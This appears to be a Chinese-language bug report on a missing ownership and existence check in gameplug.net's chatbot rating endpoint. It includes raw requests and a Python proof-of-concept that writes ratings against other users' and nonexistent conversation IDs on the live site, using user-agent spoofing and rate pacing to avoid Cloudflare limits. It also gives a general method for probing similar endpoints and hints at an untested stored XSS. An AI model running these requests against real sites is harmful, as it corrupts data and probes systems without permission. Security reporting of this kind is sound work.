# gameplug.net /api/chat/openclaw/rate/ 客服评分写入缺归属与存在性校验

## 0. 适用面与前置

- 目标：gameplug.net 客服机器人 Openclaw 的评分端点 `POST /api/chat/openclaw/rate/`。
  同族端点：`/api/chat/openclaw/`（AI 对话、建 handoff）、`/api/chat/openclaw/human/`（坐席 live 阶段，另有一条跨用户读写 IDOR 条目）、`/api/chat/openclaw/typing/`。
- 前置：任意普通 store realm 用户的有效 `Authorization: Bearer <access JWT>`（自注册即可，
  `is_staff=false` / `is_superuser=false` 不影响）。
- 不需要：`source_id` UUID、Turnstile、CSRF token、任何真实会话号、受害者在线。
- 环境：Cloudflare 前置，带桌面 Chrome UA，逐请求间隔 ≥4.4s，直连（`--noproxy '*'`）。

## 1. 身份阳性对照（必做，否则定性会被推翻）

```
GET /api/auth/profile/ HTTP/1.1
Host: gameplug.net
Authorization: Bearer <SELF_JWT>
Accept: application/json
```

→ `200 | 637B`

```json
{"id":310,"email":"<SELF_EMAIL>","is_staff":false,"is_superuser":false,"order_count":0}
```

证明所用 JWT 有效且为普通用户，排除"特权身份导致的误判"。

## 2. 端点自描述（先读契约，别猜字段）

```
OPTIONS /api/chat/openclaw/rate/ HTTP/1.1
Host: gameplug.net
Authorization: Bearer <SELF_JWT>
```

→ `200 | 380B`，`Allow: POST, OPTIONS`

```json
{"name":"Openclaw Rate",
 "description":"Store a post-conversation star rating (1-5) + optional comment.\n\nIdentity (name/email) comes from the authenticated session, not the body.\nRate-limited per IP so it can't be spammed; stars clamped to 1..5.",
 "renders":["application/json","text/html"],
 "parses":["application/json","application/x-www-form-urlencoded","multipart/form-data"]}
```

自述只承诺三件事：身份取自认证会话、按 IP 限速、stars 夹到 1..5。
**通篇没有一句提到 conversation_id 的归属校验或存在性校验** —— 这就是缺陷的语义依据。

## 3. 三发定生死（单变量，只改 conversation_id）

同一枚 JWT、同一 body 模板：

```
POST /api/chat/openclaw/rate/ HTTP/1.1
Host: gameplug.net
Authorization: Bearer <SELF_JWT>
Content-Type: application/json

{"conversation_id":<N>,"stars":5,"comment":"probe-<tag>"}
```

| N | 语义 | 实测 |
|---|---|---|
| 54 | 自己的会话（阳性对照） | `201 \| 12B {"ok": true}` |
| 53 | 另一账号 306 的会话（他人） | `201 \| 12B {"ok": true}` |
| 999999999 | 不存在的会话 | `201 \| 12B {"ok": true}` ← 决定性 |

> 字段名提示：部分采集记录把 `source_id` 脱敏渲染成 `soucommand execution validation_id`，
> 以 OPTIONS 自描述为准；`rate/` 本身完全不需要这个 UUID，只要整数。

## 4. 判据落点：第三条（不存在）才是关键

若实现是"先按 conversation_id 定位会话、再写评分"，不存在的会话号必返回 `404/403/400`。
`999999999` 返回 `201` 证明实现是：把 `(conversation_id, stars, comment, 认证身份)` **直接 INSERT 成一行评分**，
既不校验会话是否存在、也不校验归属。

因此第二条的 `201` 不代表"访问到了他人会话"，而代表"任意整数都能挂一行评分" ——
定性和定级都应按"评分数据污染"，不能按"跨用户会话访问"报。

## 5. 读侧复核：评分根本不进会话视图

```
GET /api/chat/openclaw/human/?source_id=<SELF_SRC_UUID>&conversation_id=54 HTTP/1.1
Host: gameplug.net
Authorization: Bearer <SELF_JWT>
```

→ `200 | 2542B`，响应中不含 `"probe-<tag>"`，也没有 rating 字段
（脚本断言 `has_rating_key=False`、`has_probe_comment=False`）。

即刚写入的评分连在自己会话的 human/ 视图里都不可见 —— 进一步支持"孤立评分行"判定，
而不是真实写入了某条会话。这是它与 human/ 那条跨用户读写 IDOR 的本质区别。

## 6. 同族端点对照（说明不是全局豁免，而是该视图单独缺校验）

```
POST /api/chat/openclaw/typing/ HTTP/1.1
Host: gameplug.net
Authorization: Bearer <SELF_JWT>
Content-Type: application/json

{"conversation_id":53}
```

→ `400 | 51B {"error":"source_id and conversation_id required"}`

同族的 `typing/` 明确要求 `source_id + conversation_id` 双键；`human/` 同样按
`(source_id, conversation_id)` 定位（但缺归属校验，见另一条条目）。
→ `rate/` 是这一族里**唯一只需要整数 conversation_id 就能写入**的端点，缺校验范围明确。

## 7. 影响定界（如实，不夸大）

**成立**
- 任意已认证普通用户可向客服评分表无限追加评分行：conversation_id 任填（含不存在值）、
  comment 任意文本、stars 由服务端 clamp 到 1..5，仅受 per-IP 限速约束。
- 直接后果：客服质量评分数据被伪造/污染 —— 可把任意会话刷成任意分数，或塞入海量垃圾行。

**未成立（明确排除）**
- 不构成跨用户数据读取；不构成对他人会话正文的写入；
- 未取得任何礼品卡 `code/serial/redeem_url`；未取得他人订单数据；
- 不应与 human/ 那条（finding#1374）合并为同一缺陷，两者门槛与影响不同。

**未观测**
- 评分是否有后台消费面（客服质量看板）本轮未探；
- `comment` 写入时不转义，若后台渲染未做输出编码则可能是存储型 XSS，
  但后台被 CF Access 前置，本轮未验证。

## 8. 复现脚本

```python
#!/usr/bin/env python3
# gameplug_openclaw_rate_missing_check.py
# 验证 /api/chat/openclaw/rate/ 是否缺 conversation_id 归属 + 存在性校验
# 用法: python3 gameplug_openclaw_rate_missing_check.py --base https://gameplug.net \
#         --token <SELF_JWT> [--own-conv 54] [--other-conv 53] [--sleep 4.4]
import argparse, json, ssl, time, urllib.error, urllib.request, uuid

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
CTX = ssl.create_default_context()
CTX.check_hostname = False
CTX.verify_mode = ssl.CERT_NONE


def call(base, token, method, path, body=None):
    h = {"User-Agent": UA, "Accept": "application/json, text/plain, */*",
         "Origin": base, "Referer": base + "/"}
    if token:
        h["Authorization"] = "Bearer " + token
    data = None
    if body is not None:
        data = json.dumps(body).encode()
        h["Content-Type"] = "application/json"
    req = urllib.request.Request(base + path, data=data, headers=h, method=method)
    try:
        with urllib.request.urlopen(req, timeout=40, context=CTX) as r:
            raw, code = r.read(), r.status
    except urllib.error.HTTPError as e:
        raw, code = e.read(), e.code
    txt = raw.decode("utf-8", "replace")
    print(f"=== {method} {path} -> {code} | {len(raw)}B")
    print(txt[:800])
    return code, txt


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", default="https://gameplug.net")
    ap.add_argument("--token", required=True, help="普通 store 用户的 access JWT")
    ap.add_argument("--own-conv", type=int, help="自己的 conversation_id（阳性对照）")
    ap.add_argument("--other-conv", type=int, help="他人的 conversation_id（可选）")
    ap.add_argument("--sleep", type=float, default=4.4, help="请求间隔，防 CF / per-IP 限速")
    a = ap.parse_args()
    tag = uuid.uuid4().hex[:8]

    # 1) 身份阳性对照
    call(a.base, a.token, "GET", "/api/auth/profile/")
    time.sleep(a.sleep)

    # 2) 端点自描述
    call(a.base, a.token, "OPTIONS", "/api/chat/openclaw/rate/")
    time.sleep(a.sleep)

    # 3) 三发单变量
    results = {}
    for conv, label in [(a.own_conv, "own"), (a.other_conv, "other"), (999999999, "nonexistent")]:
        if conv is None:
            continue
        c, _ = call(a.base, a.token, "POST", "/api/chat/openclaw/rate/",
                    {"conversation_id": conv, "stars": 5,
                     "comment": f"probe-{tag}-{label}"})
        results[label] = c
        time.sleep(a.sleep)

    print("\n[verdict]")
    if results.get("nonexistent") == 201:
        print("[+] 缺存在性校验：不存在的 conversation_id 也 201，服务端只是盲插评分行")
        if results.get("other") == 201:
            print("[+] 缺归属校验：他人 conversation_id 同样 201")
        print("[i] 影响定界为评分数据污染；不构成跨用户读取 / 会话正文写入")
    elif results.get("nonexistent") in (400, 403, 404):
        print("[-] 服务端对不存在的会话报错，存在性校验存在，本条不成立")
    else:
        print("[?] 结果不明确，检查是否 401 / 429 / WAF 拦截")
    if results.get("own") is None:
        print("[!] 未提供 --own-conv，缺阳性对照，建议补")


if __name__ == "__main__":
    main()
```

## 9. 迁移判据（同类 AI 客服 / 评分 / 反馈端点）

1. 先 `OPTIONS` 拿自描述，看"写入键"里有没有当前用户维度；只按业务对象 ID 定位 → 高危。
2. 三发定生死：自己的对象 ID（基线）→ 他人的对象 ID → **不存在的对象 ID**。
   第三发是分水岭：`201/200` = 服务端不查存在性，属"盲插"型缺校验；`404/403/400` = 有存在性校验，本条不成立。
3. 有存在性校验时还要再测归属（他人对象 ID 是否 `403`）；两者都缺才叫"完全无校验"。
4. 写完必须做读侧复核：换正常视图读一遍，确认这行数据到底挂在哪 —— 若在会话视图里根本不可见，
   说明是孤立行，影响只能定到"数据污染"，不能吹成"跨用户写入"。
5. 常见假阳性：把 `201` 直接当成"写进他人会话"。必须用不存在 ID 的 `201` 做反证，
   否则无法区分"写进他人会话"与"插了一行没人认领的记录"。